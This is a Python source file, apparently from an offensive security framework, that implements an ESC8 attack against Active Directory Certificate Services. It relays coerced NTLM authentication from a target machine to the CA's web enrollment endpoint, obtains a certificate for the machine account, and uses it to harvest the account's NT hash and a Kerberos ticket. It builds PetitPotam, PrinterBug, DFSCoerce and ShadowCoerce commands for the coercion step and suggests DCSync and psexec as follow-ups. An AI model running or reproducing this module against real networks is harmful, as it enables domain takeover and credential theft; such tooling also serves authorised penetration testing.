"""
winxploit.modules.ad.adcs.esc8 - ESC8: NTLM Relay to Web Enrollment
=====================================================================

Exploits **ESC8** -- NTLM relay to AD CS HTTP-based certificate
enrollment endpoints.  When a CA has *Web Enrollment* enabled (the
``certsrv`` IIS application), and NTLM authentication is permitted
without EPA (Extended Protection for Authentication), an attacker can
relay NTLM authentication from a machine account to request a
certificate on behalf of that machine.

**Vulnerability conditions**:

1. The CA has Web Enrollment enabled (``/certsrv/certfnsh.asp``).
2. The web endpoint permits NTLM authentication.
3. EPA (Channel Binding) is not enforced.
4. The attacker can coerce NTLM authentication from a target (e.g.,
   via PetitPotam, PrinterBug, DFSCoerce).

**Attack flow**:

1. Start an NTLM relay server targeting the CA web enrollment endpoint.
2. Coerce NTLM authentication from the target machine (DC, server, etc.)
   using PetitPotam, PrinterBug, or similar coercion technique.
3. The relay server forwards the NTLM auth to the CA and requests a
   certificate for the relayed machine account.
4. Authenticate with the obtained certificate via PKINIT.

**OPSEC Considerations**:

- NTLM relay generates network traffic anomalies.
- Coercion techniques generate RPC calls and SMB traffic.
- Certificate enrollment event on the CA shows the machine account.
- OPSEC rating: HIGH (active network attack).

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.modules.ad.adcs.certipy_wrapper import CertipyWrapper


class ESC8Module(BaseModule):
    """Exploit ESC8: relay NTLM authentication to AD CS HTTP web
    enrollment to obtain certificates for machine accounts.

    Typical usage::

        use ad/adcs/esc8
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME lowpriv
        set PASSWORD Summer2024!
        set CA_NAME corp-CA
        set CA_HOST ca.corp.local
        set COERCE_TARGET dc01.corp.local
        set LISTENER_IP 10.0.0.50
        set COERCE_METHOD PETITPOTAM
        run
    """

    name = "ad/adcs/esc8"
    description = (
        "ESC8 -- NTLM relay to AD CS HTTP web enrollment endpoint "
        "to obtain machine account certificates"
    )
    authors = [
        "Will Schroeder (Certified Pre-Owned)",
        "Lee Christensen (Certified Pre-Owned)",
        "Lionel Gilles (PetitPotam)",
        "Oliver Lyak (Certipy)",
        "Hackchive Labs",
    ]
    references = [
        "https://posts.specterops.io/certified-pre-owned-d95910965cd2",
        "https://github.com/ly4k/Certipy",
        "https://github.com/topotam/PetitPotam",
        "https://attack.mitre.org/techniques/T1649/",
        "https://attack.mitre.org/techniques/T1557/001/",
    ]
    mitre_attack = ["T1649", "T1557.001"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "NTLM relay network traffic",
        "RPC coercion calls (PetitPotam, PrinterBug, etc.)",
        "Certificate enrollment event (Event ID 4887) for machine account",
        "SMB/HTTP connections between attacker, target, and CA",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = False

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username (for coercion trigger)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="CA_NAME",
            description="Certificate Authority name",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="CA_HOST",
            description="CA server hostname or IP (web enrollment endpoint)",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="COERCE_TARGET",
            description="Target host to coerce NTLM auth from (e.g. DC)",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="LISTENER_IP",
            description="IP address for the NTLM relay listener",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="LISTENER_PORT",
            description="Port for the NTLM relay listener",
            option_type=OptionType.PORT,
            required=True,
            default=80,
        )
        self.register_option(
            name="COERCE_METHOD",
            description="Authentication coercion method",
            option_type=OptionType.ENUM,
            required=True,
            default="PETITPOTAM",
            choices=["PETITPOTAM", "PRINTERBUG", "DFSCOERCE", "SHADOWCOERCE"],
        )
        self.register_option(
            name="TEMPLATE_NAME",
            description="Template for the relay request",
            option_type=OptionType.STRING,
            required=True,
            default="DomainController",
        )

    async def check(self, session: Any) -> CheckResult:
        """Check if the CA has web enrollment enabled and accessible."""
        wrapper = self._build_wrapper()

        try:
            find_result = await wrapper.find(
                session,
                vulnerable=True,
                json_output=True,
                stdout_output=True,
            )

            ca_name = self.get_option("CA_NAME")
            for ca in find_result.cas:
                if ca.ca_name.lower() == ca_name.lower():
                    if any("ESC8" in v.upper() for v in ca.vulnerabilities):
                        return CheckResult.likely_vulnerable(
                            confidence=0.90,
                            details=(
                                f"CA '{ca_name}' has web enrollment enabled "
                                f"without EPA (ESC8)"
                            ),
                        )
                    if ca.web_enrollment and ca.web_enrollment.lower() in (
                        "enabled", "true", "yes",
                    ):
                        return CheckResult.likely_vulnerable(
                            confidence=0.75,
                            details=(
                                f"CA '{ca_name}' has web enrollment: "
                                f"{ca.web_enrollment} (needs EPA check)"
                            ),
                        )

            # Try direct HTTP probe
            ca_host = self.get_option("CA_HOST")
            probe_ok = await self._probe_web_enrollment(session, ca_host)
            if probe_ok:
                return CheckResult.likely_vulnerable(
                    confidence=0.80,
                    details=f"Web enrollment endpoint accessible at {ca_host}",
                )

            return CheckResult.not_vulnerable(
                details="Web enrollment does not appear to be enabled",
            )
        except Exception as exc:
            return CheckResult(
                vulnerable=False, confidence=0.0, details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute ESC8 NTLM relay attack."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        artifacts: list[Artifact] = []

        ca_name = self.get_option("CA_NAME")
        ca_host = self.get_option("CA_HOST")
        coerce_target = self.get_option("COERCE_TARGET")
        listener_ip = self.get_option("LISTENER_IP")
        listener_port = self.get_option("LISTENER_PORT")
        coerce_method = self.get_option("COERCE_METHOD")
        template_name = self.get_option("TEMPLATE_NAME")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")

        output_lines.append("=" * 72)
        output_lines.append("  ESC8 -- NTLM Relay to Web Enrollment")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:      {self.get_option('RHOST')}")
        output_lines.append(f"  Domain:         {domain}")
        output_lines.append(f"  CA:             {ca_name}")
        output_lines.append(f"  CA host:        {ca_host}")
        output_lines.append(f"  Coerce target:  {coerce_target}")
        output_lines.append(f"  Listener:       {listener_ip}:{listener_port}")
        output_lines.append(f"  Coerce method:  {coerce_method}")
        output_lines.append(f"  Template:       {template_name}")
        output_lines.append("")

        wrapper = self._build_wrapper()

        try:
            # ------------------------------------------------------------------
            # Step 1: Start NTLM relay
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 1: Starting NTLM relay server ...")
            output_lines.append(
                f"[*]   Target: http://{ca_host}/certsrv/certfnsh.asp"
            )

            relay_ok, relay_out = await wrapper.relay_start(
                session,
                ca=ca_name,
                template=template_name,
                target_ip=ca_host,
                port=listener_port,
            )
            output_lines.append(
                f"[{'+'if relay_ok else '-'}] Relay server: "
                f"{'started' if relay_ok else 'failed to start'}"
            )
            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 2: Trigger NTLM coercion
            # ------------------------------------------------------------------
            output_lines.append(f"[*] Step 2: Triggering {coerce_method} coercion ...")
            output_lines.append(f"[*]   Target: {coerce_target}")
            output_lines.append(f"[*]   Callback: {listener_ip}")

            coerce_ok = await self._trigger_coercion(
                session, coerce_method, coerce_target, listener_ip,
                domain, username, password, ntlm_hash,
            )

            if coerce_ok:
                output_lines.append(f"[+] {coerce_method} coercion triggered!")
            else:
                output_lines.append(f"[-] {coerce_method} coercion failed")
                output_lines.append(
                    "[*]   The target may not be vulnerable to this coercion method"
                )
            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 3: Check for captured certificate
            # ------------------------------------------------------------------
            output_lines.append(
                "[*] Step 3: Waiting for relayed certificate ..."
            )

            # In a real attack, we'd wait for the relay to complete.
            # Here we check for the resulting PFX file.
            pfx_pattern = f"{coerce_target.split('.')[0]}.pfx"
            output_lines.append(f"[*]   Looking for: {pfx_pattern}")

            # Try to authenticate if we got a certificate
            auth_result = await wrapper.auth(
                session,
                pfx=pfx_pattern,
                domain=domain,
                dc_ip=self.get_option("RHOST"),
            )

            if auth_result.success:
                output_lines.append("[+] Certificate relay successful!")
                artifacts.append(Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=pfx_pattern,
                    action=ArtifactAction.CREATED,
                    description=f"ESC8 relayed certificate for {coerce_target}",
                ))

                if auth_result.nt_hash:
                    output_lines.append(f"[+]   NT hash: {auth_result.nt_hash}")
                    credentials.append(CredentialInfo(
                        cred_type="ntlm_hash",
                        domain=domain,
                        username=auth_result.username or coerce_target,
                        value=auth_result.nt_hash,
                        source=f"ESC8 NTLM relay via {coerce_method}",
                    ))
                if auth_result.ccache_path:
                    output_lines.append(f"[+]   ccache: {auth_result.ccache_path}")
                    artifacts.append(Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=auth_result.ccache_path,
                        action=ArtifactAction.CREATED,
                        description="TGT from ESC8 relay",
                    ))
            else:
                output_lines.append(
                    "[-] Certificate relay/authentication did not complete"
                )
                output_lines.append(
                    "[*]   Ensure coercion was successful and the relay captured the auth"
                )

            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  ESC8 RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(f"  Coerce method:  {coerce_method}")
            output_lines.append(
                f"  Relay success:  {'Yes' if auth_result.success else 'No'}"
            )
            if auth_result.nt_hash:
                output_lines.append(f"  NT hash:        {auth_result.nt_hash}")
            output_lines.append("=" * 72)

        except Exception as exc:
            return ModuleResult.failure(
                error=f"ESC8 exploitation failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "esc_variant": "ESC8",
                "ca_name": ca_name,
                "coerce_target": coerce_target,
                "coerce_method": coerce_method,
                "relay_success": auth_result.success,
                "nt_hash": auth_result.nt_hash,
            },
            credentials_found=credentials,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1649", "T1557.001"],
            next_recommended=[
                "credential/kerberos/dcsync",
                "lateral/psexec",
                "ad/adcs/esc1",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _probe_web_enrollment(
        self, session: Any, ca_host: str,
    ) -> bool:
        """Probe the CA web enrollment endpoint."""
        try:
            result = await session.execute(
                f"curl -sk -o /dev/null -w '%{{http_code}}' "
                f"'https://{ca_host}/certsrv/' --connect-timeout 5"
            )
            stdout = result.stdout if hasattr(result, "stdout") else str(result)
            code = stdout.strip().strip("'")
            return code in ("200", "401", "403")
        except Exception:
            return False

    async def _trigger_coercion(
        self,
        session: Any,
        method: str,
        target: str,
        listener: str,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
    ) -> bool:
        """Trigger NTLM authentication coercion from the target."""
        auth = f"{domain}/{username}"
        if password:
            auth += f":{password}"

        if method == "PETITPOTAM":
            cmd = (
                f"python3 -m petitpotam {listener} {target} "
                f"-u {username} -p '{password or ''}' -d {domain}"
            )
        elif method == "PRINTERBUG":
            cmd = (
                f"python3 -m printerbug {auth}@{target} {listener}"
            )
        elif method == "DFSCOERCE":
            cmd = (
                f"python3 -m dfscoerce -u {username} -p '{password or ''}' "
                f"-d {domain} {listener} {target}"
            )
        elif method == "SHADOWCOERCE":
            cmd = (
                f"python3 -m shadowcoerce -u {username} -p '{password or ''}' "
                f"-d {domain} {listener} {target}"
            )
        else:
            return False

        try:
            result = await session.execute(cmd)
            stdout = result.stdout if hasattr(result, "stdout") else str(result)
            rc = getattr(result, "return_code", -1)
            return rc == 0 or "success" in stdout.lower()
        except Exception:
            return False

    def _build_wrapper(self) -> CertipyWrapper:
        return CertipyWrapper(
            target=self.get_option("RHOST"),
            domain=self.get_option("DOMAIN"),
            username=self.get_option("USERNAME"),
            password=self.get_option("PASSWORD"),
            ntlm_hash=self.get_option("NTLM_HASH"),
        )
